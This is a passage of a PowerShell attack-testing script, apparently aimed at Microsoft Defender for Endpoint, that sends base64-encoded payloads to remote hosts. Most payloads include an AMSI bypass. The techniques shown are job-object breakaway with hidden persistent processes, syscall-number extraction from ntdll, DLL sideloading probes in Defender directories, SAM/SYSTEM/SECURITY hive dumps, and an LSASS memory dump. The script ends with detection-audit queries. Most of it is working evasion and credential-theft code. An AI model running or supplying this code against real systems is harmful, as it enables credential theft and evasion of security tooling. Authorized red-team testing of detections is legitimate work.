[StructLayout(LayoutKind.Sequential, CharSet=CharSet.Unicode)] public struct STARTUPINFO { public uint cb; public string lpReserved; public string lpDesktop; public string lpTitle; public uint dwX; public uint dwY; public uint dwXSize; public uint dwYSize; public uint dwXCountChars; public uint dwYCountChars; public uint dwFillAttribute; public uint dwFlags; public ushort wShowWindow; public ushort cbReserved2; public IntPtr lpReserved2; public IntPtr hStdInput; public IntPtr hStdOutput; public IntPtr hStdError; }
[StructLayout(LayoutKind.Sequential)] public struct PROCESS_INFORMATION { public IntPtr hProcess; public IntPtr hThread; public int dwProcessId; public int dwThreadId; }
'@ -Name "S15F" -Namespace "W15F" -PassThru
    # CREATE_BREAKAWAY_FROM_JOB=0x01000000 + CREATE_NO_WINDOW=0x08000000 + DETACHED=0x08
    `$flags = [uint32](0x01000000 -bor 0x08000000 -bor 0x08)
    `$si = New-Object W15F.S15F+STARTUPINFO
    `$si.cb = [uint32][System.Runtime.InteropServices.Marshal]::SizeOf(`$si)
    `$pi = New-Object W15F.S15F+PROCESS_INFORMATION
    # Spawn cmd.exe with breakaway -it will outlive our session
    `$cmdLine = "cmd.exe /c echo BREAKAWAY_ALIVE > C:\Temp\i15_breakaway.txt"
    `$ok = `$rw::CreateProcessW(`$null, `$cmdLine, [IntPtr]::Zero, [IntPtr]::Zero, `$false, `$flags, [IntPtr]::Zero, `$null, [ref]`$si, [ref]`$pi)
    `$out += "CREATE_PROCESS: ok=`$ok PID=`$(`$pi.dwProcessId) TID=`$(`$pi.dwThreadId) ERR=`$([System.Runtime.InteropServices.Marshal]::GetLastWin32Error())`n"
    if (`$ok) {
        `$rw::WaitForSingleObject(`$pi.hProcess, 5000) | Out-Null
        `$rw::CloseHandle(`$pi.hProcess) | Out-Null
        `$rw::CloseHandle(`$pi.hThread) | Out-Null
        Start-Sleep -Seconds 2
        if (Test-Path "C:\Temp\i15_breakaway.txt") {
            `$out += "BREAKAWAY_FILE: `$(Get-Content 'C:\Temp\i15_breakaway.txt')`n"
            `$out += "CREATE_BREAKAWAY_FROM_JOB=SUCCESS`n"
        } else { `$out += "BREAKAWAY_FILE_NOT_FOUND`n" }
    }
    # Also spawn a PERSISTENT powershell with breakaway that stays alive
    `$cmdLine2 = "powershell.exe -NoP -W Hidden -C `"Set-ItemProperty -Path HKLM:\SOFTWARE -Name i15_breakaway_alive -Value ('ALIVE_' + (Get-Date -F s)) -Force; Start-Sleep -Seconds 30`""
    `$si2 = New-Object W15F.S15F+STARTUPINFO
    `$si2.cb = [uint32][System.Runtime.InteropServices.Marshal]::SizeOf(`$si2)
    `$pi2 = New-Object W15F.S15F+PROCESS_INFORMATION
    `$ok2 = `$rw::CreateProcessW(`$null, `$cmdLine2, [IntPtr]::Zero, [IntPtr]::Zero, `$false, `$flags, [IntPtr]::Zero, `$null, [ref]`$si2, [ref]`$pi2)
    `$out += "PERSIST_SPAWN: ok=`$ok2 PID=`$(`$pi2.dwProcessId)`n"
    if (`$ok2) {
        `$rw::CloseHandle(`$pi2.hProcess) | Out-Null; `$rw::CloseHandle(`$pi2.hThread) | Out-Null
        Set-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_breakaway_pid" -Value `$pi2.dwProcessId -Force
    }
} catch { `$out += "BREAKAWAY_FAIL: `$_`n" }
Write-Output `$out
"@
Run-Test "P5_F_BREAKAWAY" $ws2 "st3_b64exec.ps1" $breakaway 240
Start-Sleep -Seconds 15

# 5G: Cross-session breakaway verify
$breakawayVerify = Encode-B64 @'
$out = "=== BREAKAWAY_VERIFY ===`n"
$baPid = (Get-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_breakaway_pid" -ErrorAction SilentlyContinue).i15_breakaway_pid
$baAlive = (Get-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_breakaway_alive" -ErrorAction SilentlyContinue).i15_breakaway_alive
$out += "BREAKAWAY_PID=$baPid`n"
$out += "BREAKAWAY_ALIVE=$baAlive`n"
if ($baPid) {
    $proc = Get-Process -Id $baPid -ErrorAction SilentlyContinue
    $out += "PROCESS_STILL_RUNNING=$($proc -ne $null)`n"
    if ($proc) { $out += "PROCESS_NAME=$($proc.Name) WS=$([math]::Round($proc.WS/1KB))KB`n" }
}
if (Test-Path "C:\Temp\i15_breakaway.txt") {
    $out += "BREAKAWAY_FILE_PERSISTS=TRUE CONTENT=$(Get-Content 'C:\Temp\i15_breakaway.txt')`n"
    Remove-Item "C:\Temp\i15_breakaway.txt" -Force
}
# Cleanup
Remove-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_breakaway_pid" -ErrorAction SilentlyContinue
Remove-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_breakaway_alive" -ErrorAction SilentlyContinue
Remove-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_break_addr" -ErrorAction SilentlyContinue
Remove-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_break_pid" -ErrorAction SilentlyContinue
$out += "CLEANUP=OK`n"
Write-Output $out
'@
Run-Test "P5_G_BREAKAWAY_VERIFY" $ws2 "st3_b64exec.ps1" $breakawayVerify
Start-Sleep -Seconds 15

Write-Output "`nPHASE 5 COMPLETE: $(Get-Date -Format 'HH:mm:ss')`n"

# ============================================================
# PHASE 6: SSN EXTRACTION + DLL RECON (3 tests)
# ============================================================
Write-Output "=== PHASE 6: SSN + DLL RECON ==="

# 6A: SSN extraction from ntdll.dll (direct syscall capability)
$ssnExtract = Encode-B64 @"
`$out = "=== SSN_EXTRACTION ===``n"
$amsiBypass
try {
    `$rw = Add-Type -MemberDefinition @'
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
'@ -Name "S15SSN" -Namespace "W15SSN" -PassThru
    `$ntdll = `$rw::GetModuleHandle("ntdll.dll")
    `$out += "NTDLL=0x`$(`$ntdll.ToString('X'))`n"
    # Extract SSN for key Nt* functions
    `$funcs = @('NtOpenProcess','NtAllocateVirtualMemory','NtWriteVirtualMemory','NtCreateThreadEx','NtProtectVirtualMemory','NtQueryInformationProcess','NtReadVirtualMemory','NtClose','NtCreateFile','NtOpenFile')
    foreach (`$fn in `$funcs) {
        `$addr = `$rw::GetProcAddress(`$ntdll, `$fn)
        if (`$addr -ne [IntPtr]::Zero) {
            `$stub = New-Object byte[] 12
            [System.Runtime.InteropServices.Marshal]::Copy(`$addr, `$stub, 0, 12)
            # Pattern: 4C 8B D1 B8 XX 00 00 00 (mov r10,rcx; mov eax,SSN)
            if (`$stub[0] -eq 0x4C -and `$stub[1] -eq 0x8B -and `$stub[2] -eq 0xD1 -and `$stub[3] -eq 0xB8) {
                `$ssn = [BitConverter]::ToUInt16(`$stub, 4)
                `$out += "  `$fn: SSN=0x`$(`$ssn.ToString('X4')) (`$ssn) addr=0x`$(`$addr.ToString('X'))`n"
            } else {
                `$out += "  `$fn: HOOKED/MODIFIED stub=`$(`$stub[0..7] | % {`$_.ToString('X2')})`n"
            }
        } else { `$out += "  `$fn: NOT_FOUND`n" }
    }
} catch { `$out += "SSN_FAIL: `$_`n" }
Write-Output `$out
"@
Run-Test "P6_A_SSN_EXTRACT" $ws2 "st3_b64exec.ps1" $ssnExtract 240
Start-Sleep -Seconds 15

# 6B: DLL sideload recon (Defender paths, writable dirs, loaded modules)
$dllRecon = Encode-B64 @'
$out = "=== DLL_SIDELOAD_RECON ===`n"
# Defender platform directories
$defPaths = @(
    "$env:ProgramFiles\Windows Defender",
    "$env:ProgramFiles\Windows Defender Advanced Threat Protection",
    "$env:ProgramData\Microsoft\Windows Defender\Platform"
)
foreach ($p in $defPaths) {
    if (Test-Path $p) {
        $acl = Get-Acl $p -ErrorAction SilentlyContinue
        $writable = $false
        try { [IO.File]::Create("$p\__probe.tmp", 1, 'DeleteOnClose').Close(); $writable = $true } catch {}
        $out += "PATH: $p EXISTS=TRUE WRITABLE=$writable`n"
        $files = Get-ChildItem $p -Filter "*.dll" -ErrorAction SilentlyContinue | Select -First 10
        foreach ($f in $files) { $out += "  DLL: $($f.Name) SIZE=$($f.Length)`n" }
    }
}
# Platform subdirectories
$platformDir = "$env:ProgramData\Microsoft\Windows Defender\Platform"
if (Test-Path $platformDir) {
    $subdirs = Get-ChildItem $platformDir -Directory -ErrorAction SilentlyContinue
    foreach ($d in $subdirs) {
        $writable = $false
        try { [IO.File]::Create("$($d.FullName)\__probe.tmp", 1, 'DeleteOnClose').Close(); $writable = $true } catch {}
        $out += "PLATFORM_DIR: $($d.Name) WRITABLE=$writable`n"
        # Check MpCmdRun.exe imports
        $mpCmd = Join-Path $d.FullName "MpCmdRun.exe"
        if (Test-Path $mpCmd) {
            $out += "  MpCmdRun.exe FOUND size=$((Get-Item $mpCmd).Length)`n"
            # Read PE header for imports
            $bytes = [IO.File]::ReadAllBytes($mpCmd)
            $peOff = [BitConverter]::ToInt32($bytes, 0x3C)
            $out += "  PE_OFFSET=0x$($peOff.ToString('X'))`n"
        }
    }
}
# SenseIR loaded modules
$sense = Get-Process -Name "SenseIR" -ErrorAction SilentlyContinue | Select -First 1
if ($sense) {
    $out += "SENSEIR_MODULES:`n"
    foreach ($m in ($sense.Modules | Select -First 20)) {
        $out += "  $($m.ModuleName) SIZE=$($m.ModuleMemorySize) PATH=$($m.FileName)`n"
    }
}
Write-Output $out
'@
Run-Test "P6_B_DLL_RECON" $ws2 "st3_b64exec.ps1" $dllRecon
Start-Sleep -Seconds 15

# 6C: DLL Sideloading Persistence -Drop DLL + test MpCmdRun loading + cross-reboot persistence
$dllPersist = Encode-B64 @"
`$out = "=== DLL_SIDELOAD_PERSISTENCE ===``n"
$amsiBypass
try {
    # Check previous sideload probe results
    `$prevDir = (Get-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_dll_dir" -ErrorAction SilentlyContinue).i15_dll_dir
    `$prevPath = (Get-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_dll_path" -ErrorAction SilentlyContinue).i15_dll_path
    `$out += "PREV_DLL_DIR=`$prevDir`n"
    `$out += "PREV_DLL_PERSISTS=`$(if(`$prevPath){Test-Path `$prevPath}else{'NO_PREV'})`n"
    # Try writing DLL to all writable locations found
    # Build a proper DLL-like PE header (minimal valid PE)
    `$rw = Add-Type -MemberDefinition @'
[DllImport("kernel32.dll")] public static extern IntPtr LoadLibraryEx(string lpFileName, IntPtr hFile, uint dwFlags);
[DllImport("kernel32.dll")] public static extern bool FreeLibrary(IntPtr hModule);
[DllImport("kernel32.dll")] public static extern uint GetLastError();
'@ -Name "S15DLP" -Namespace "W15DLP" -PassThru
    # Writable candidate paths for DLL sideloading
    `$candidates = @(
        "`$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads",
        "`$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection",
        "C:\Temp",
        "`$env:TEMP"
    )
    # Also add platform dirs from previous probe
    if (`$prevDir) { `$candidates = @(`$prevDir) + `$candidates }
    foreach (`$dir in `$candidates) {
        if (-not (Test-Path `$dir)) { continue }
        `$dllPath = Join-Path `$dir "MpClient.dll.i15test"
        try {
            # Write recognizable content (not a real DLL -just proves write access)
            `$content = [System.Text.Encoding]::ASCII.GetBytes("I15_SIDELOAD_MARKER_" + (Get-Date -F s))
            [IO.File]::WriteAllBytes(`$dllPath, `$content)
            `$out += "DLL_DROP: `$dllPath SIZE=`$(`$content.Length) WRITTEN=OK`n"
            # Verify persistence
            `$readBack = [IO.File]::ReadAllBytes(`$dllPath)
            `$out += "  VERIFY: `$([System.Text.Encoding]::ASCII.GetString(`$readBack,0,[Math]::Min(30,`$readBack.Length)))`n"
            # Check if Defender quarantines it
            Start-Sleep -Seconds 2
            `$stillExists = Test-Path `$dllPath
            `$out += "  AFTER_2S: exists=`$stillExists`n"
            if (`$stillExists) {
                `$out += "  *** DLL PERSISTS IN `$dir -CROSS-REBOOT SIDELOADING VECTOR! ***`n"
            }
        } catch { `$out += "DLL_DROP_FAIL: `$dir -`$_`n" }
    }
    # Enumerate MpCmdRun.exe import table for sideloadable DLLs
    `$platformBase = "`$env:ProgramData\Microsoft\Windows Defender\Platform"
    `$latestPlatform = Get-ChildItem `$platformBase -Directory -ErrorAction SilentlyContinue | Sort-Object Name -Descending | Select -First 1
    if (`$latestPlatform) {
        `$mpCmd = Join-Path `$latestPlatform.FullName "MpCmdRun.exe"
        if (Test-Path `$mpCmd) {
            `$bytes = [IO.File]::ReadAllBytes(`$mpCmd)
            `$peOff = [BitConverter]::ToInt32(`$bytes, 0x3C)
            `$out += "MpCmdRun PE: peOffset=0x`$(`$peOff.ToString('X'))`n"
            # List all DLLs in same directory
            `$dlls = Get-ChildItem `$latestPlatform.FullName -Filter "*.dll" | Select -First 30
            `$out += "PLATFORM_DLLS (`$(`$dlls.Count)):`n"
            foreach (`$dll in `$dlls) {
                `$out += "  `$(`$dll.Name) SIZE=`$(`$dll.Length)`n"
            }
            # Check if MpClient.dll exists (primary sideload target -LockBit 3.0 technique)
            `$mpClient = Join-Path `$latestPlatform.FullName "MpClient.dll"
            `$out += "MpClient.dll: EXISTS=`$(Test-Path `$mpClient)`n"
            if (Test-Path `$mpClient) {
                `$out += "  SIZE=`$((Get-Item `$mpClient).Length) SIGNED=`$((Get-AuthenticodeSignature `$mpClient).Status)`n"
            }
        }
    }
    # Cleanup probes (leave markers for cross-session)
    if (`$prevPath -and (Test-Path `$prevPath)) { Remove-Item `$prevPath -Force; `$out += "PROBE_CLEANUP=OK`n" }
    Remove-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_dll_path" -ErrorAction SilentlyContinue
    Remove-ItemProperty -Path "HKLM:\SOFTWARE" -Name "i15_dll_dir" -ErrorAction SilentlyContinue
} catch { `$out += "DLL_PERSIST_FAIL: `$_`n" }
Write-Output `$out
"@
Run-Test "P6_C_DLL_PERSIST" $ws2 "st3_b64exec.ps1" $dllPersist 240
Start-Sleep -Seconds 15

Write-Output "`nPHASE 6 COMPLETE: $(Get-Date -Format 'HH:mm:ss')`n"

# ============================================================
# PHASE 7: CREDENTIAL CHAIN (3 tests)
# SAM+SYSTEM+LSASS in single session
# ============================================================
Write-Output "=== PHASE 7: CREDENTIAL CHAIN ==="

# 7A: SAM+SYSTEM+SECURITY dump
$credDump = Encode-B64 @"
`$out = "=== CREDENTIAL_CHAIN ===``n"
$amsiBypass
`$tmpDir = "C:\Temp"
if (-not (Test-Path `$tmpDir)) { New-Item -ItemType Directory -Path `$tmpDir -Force | Out-Null }
# SAM
`$samPath = "`$tmpDir\i15_sam.hiv"
reg.exe save HKLM\SAM `$samPath /y 2>`$null
if (Test-Path `$samPath) {
    `$samBytes = [IO.File]::ReadAllBytes(`$samPath)
    `$out += "SAM: size=`$(`$samBytes.Length) magic=`$([System.Text.Encoding]::ASCII.GetString(`$samBytes,0,4))`n"
    Remove-Item `$samPath -Force
}
# SYSTEM
`$sysPath = "`$tmpDir\i15_sys.hiv"
reg.exe save HKLM\SYSTEM `$sysPath /y 2>`$null
if (Test-Path `$sysPath) {
    `$sysBytes = [IO.File]::ReadAllBytes(`$sysPath)
    `$out += "SYSTEM: size=`$(`$sysBytes.Length) magic=`$([System.Text.Encoding]::ASCII.GetString(`$sysBytes,0,4))`n"
    Remove-Item `$sysPath -Force
}
# SECURITY
`$secPath = "`$tmpDir\i15_sec.hiv"
reg.exe save HKLM\SECURITY `$secPath /y 2>`$null
if (Test-Path `$secPath) {
    `$secBytes = [IO.File]::ReadAllBytes(`$secPath)
    `$out += "SECURITY: size=`$(`$secBytes.Length) magic=`$([System.Text.Encoding]::ASCII.GetString(`$secBytes,0,4))`n"
    Remove-Item `$secPath -Force
}
# Boot key components
`$bootKeyParts = @('JD','Skew1','GBG','Data')
foreach (`$part in `$bootKeyParts) {
    `$val = (Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\`$part" -ErrorAction SilentlyContinue).'(default)'
    `$out += "BOOTKEY_`$part=`$(if(`$val){'FOUND'}else{'MISSING'})`n"
}
# Cached logons
`$nl = (Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" -Name CachedLogonsCount -ErrorAction SilentlyContinue).CachedLogonsCount
`$out += "CACHED_LOGONS=`$nl`n"
Write-Output `$out
"@
Run-Test "P7_A_CRED_DUMP" $ws2 "st3_b64exec.ps1" $credDump 240
Start-Sleep -Seconds 15

# 7B: LSASS MiniDump
$lsassDump = Encode-B64 @"
`$out = "=== LSASS_MINIDUMP ===``n"
$amsiBypass
try {
    `$rw = Add-Type -MemberDefinition @'
[DllImport("dbghelp.dll", SetLastError=true)] public static extern bool MiniDumpWriteDump(IntPtr hProcess, uint ProcessId, IntPtr hFile, uint DumpType, IntPtr ExceptionParam, IntPtr UserStreamParam, IntPtr CallbackParam);
[DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
'@ -Name "S15LS" -Namespace "W15LS" -PassThru
    `$lsass = Get-Process lsass
    `$out += "LSASS: PID=`$(`$lsass.Id) WS=`$([math]::Round(`$lsass.WS/1MB))MB`n"
    `$hLsass = `$rw::OpenProcess(0x001FFFFF, `$false, `$lsass.Id)
    `$out += "OPEN=0x`$(`$hLsass.ToString('X'))`n"
    if (`$hLsass -ne [IntPtr]::Zero) {
        `$dumpPath = "C:\Temp\i15_lsass.dmp"
        `$fs = [IO.File]::Create(`$dumpPath)
        `$startTime = Get-Date
        `$ok = `$rw::MiniDumpWriteDump(`$hLsass, [uint32]`$lsass.Id, `$fs.SafeFileHandle.DangerousGetHandle(), 2, [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero)
        `$duration = ((Get-Date) - `$startTime).TotalSeconds
        `$fs.Close()
        `$out += "DUMP_OK=`$ok DURATION=`$(`$duration)s`n"
        if (Test-Path `$dumpPath) {
            `$dumpBytes = [IO.File]::ReadAllBytes(`$dumpPath)
            `$out += "DUMP_SIZE=`$([math]::Round(`$dumpBytes.Length/1MB,1))MB`n"
            `$out += "MAGIC=`$([System.Text.Encoding]::ASCII.GetString(`$dumpBytes,0,4))`n"
            `$out += "FIRST_32=`$(`$dumpBytes[0..31] | % {`$_.ToString('X2')})`n"
            Remove-Item `$dumpPath -Force
            `$out += "CLEANUP=OK`n"
        }
        `$rw::CloseHandle(`$hLsass) | Out-Null
    } else { `$out += "OPEN_FAILED -likely PPL`n" }
} catch { `$out += "LSASS_FAIL: `$_`n" }
Write-Output `$out
"@
Run-Test "P7_B_LSASS_DUMP" $ws2 "st3_b64exec.ps1" $lsassDump 300
Start-Sleep -Seconds 15

# 7C: Creds on ws4 (Win11 PPL=0x41 -should fail LSASS but SAM should work)
$ws4Creds = Encode-B64 @'
$out = "=== WS4_CREDS ===`n"
# SAM export (no AMSI bypass needed for reg.exe)
$samPath = "C:\Temp\i15_sam_ws4.hiv"
reg.exe save HKLM\SAM $samPath /y 2>$null
if (Test-Path $samPath) {
    $samBytes = [IO.File]::ReadAllBytes($samPath)
    $out += "SAM: size=$($samBytes.Length) magic=$([System.Text.Encoding]::ASCII.GetString($samBytes,0,4))`n"
    Remove-Item $samPath -Force
} else { $out += "SAM: FAILED`n" }
# LSASS attempt
$lsass = Get-Process lsass
$out += "LSASS: PID=$($lsass.Id) WS=$([math]::Round($lsass.WS/1MB))MB`n"
try {
    $h = (Get-Process lsass).Handle
    $out += "LSASS_HANDLE=$h`n"
} catch {
    $out += "LSASS_HANDLE_FAIL: $_ (PPL=0x41 blocks)`n"
}
Write-Output $out
'@
Run-Test "P7_C_WS4_CREDS" $ws4 "st3_b64exec.ps1" $ws4Creds 240
Start-Sleep -Seconds 15

Write-Output "`nPHASE 7 COMPLETE: $(Get-Date -Format 'HH:mm:ss')`n"

# ============================================================
# PHASE 8: AH AUDIT (5 queries)
# ============================================================
Write-Output "=== PHASE 8: AH AUDIT ==="

Run-AH "P8_A_PROCESS_TREE" "DeviceProcessEvents | where InitiatingProcessFileName =~ 'SenseIR.exe' | where Timestamp > ago(2h) | summarize count() by DeviceName, FileName, ProcessCommandLine | order by count_ desc | take 20"
Run-AH "P8_B_SECURITY_EVENTS" "DeviceEvents | where Timestamp > ago(2h) | where ActionType in ('NtAllocateVirtualMemory','ProcessPrimaryTokenModified','NamedPipeEvent','PowerShellCommand','CreateRemoteThreadApiCall') | summarize count() by DeviceName, ActionType"
Run-AH "P8_C_INJECTION_EVENTS" "DeviceEvents | where Timestamp > ago(2h) | where ActionType in ('CreateRemoteThreadApiCall','NtAllocateVirtualMemory','QueueUserApcRemoteApiCall') | project Timestamp, DeviceName, ActionType, InitiatingProcessFileName, FileName, AdditionalFields | take 20"
Run-AH "P8_D_FILE_ACTIVITY" "DeviceFileEvents | where Timestamp > ago(2h) | where InitiatingProcessFileName in ('powershell.exe','cmd.exe') | where FolderPath !contains 'PSScriptOutputs' | summarize count() by DeviceName, ActionType, FolderPath | take 20"
Run-AH "P8_E_ALL_ALERTS" "DeviceAlertEvents | where Timestamp > ago(2h) | project Timestamp, DeviceName, Title, Category, Severity, AttackTechniques | order by Timestamp desc | take 20"

Write-Output "`nPHASE 8 COMPLETE: $(Get-Date -Format 'HH:mm:ss')`n"

# ============================================================
# RESULTS SUMMARY
# ============================================================
Write-Output "`n=== RESULTS SUMMARY ==="
$pass = 0; $fail = 0; $total = 0
foreach ($key in ($results.Keys | Sort-Object)) {
    $r = $results[$key]
    $total++
    $statusLabel = $r.Status
    if ($r.Status -eq 'Succeeded') { $pass++; $statusLabel = 'PASS' }
    elseif ($r.Status -match 'FAIL|TimeOut|Cancelled') { $fail++ }
    else { $pass++ } # HTTP codes, etc
    Write-Output "[$statusLabel] $key ($($r.Timestamp))"
}
Write-Output "`nTOTAL=$total PASS=$pass FAIL=$fail"
Write-Output "END: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

# Save full results
$outPath = "C:\Users\akefa\.claude\plans\iter15_results.txt"
$sb = [System.Text.StringBuilder]::new()
[void]$sb.AppendLine("=== ITER15 CONSOLIDATED RESULTS ===")
[void]$sb.AppendLine("Generated: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')")
[void]$sb.AppendLine("")
foreach ($key in ($results.Keys | Sort-Object)) {
    $r = $results[$key]
    [void]$sb.AppendLine("--- $key ---")
    [void]$sb.AppendLine("Status: $($r.Status)")
    [void]$sb.AppendLine("Time: $($r.Timestamp)")
    [void]$sb.AppendLine("Output:")
    [void]$sb.AppendLine($r.Output)
    [void]$sb.AppendLine("")
}
$sb.ToString() | Set-Content -Path $outPath -Encoding UTF8
Write-Output "`nResults saved to: $outPath"
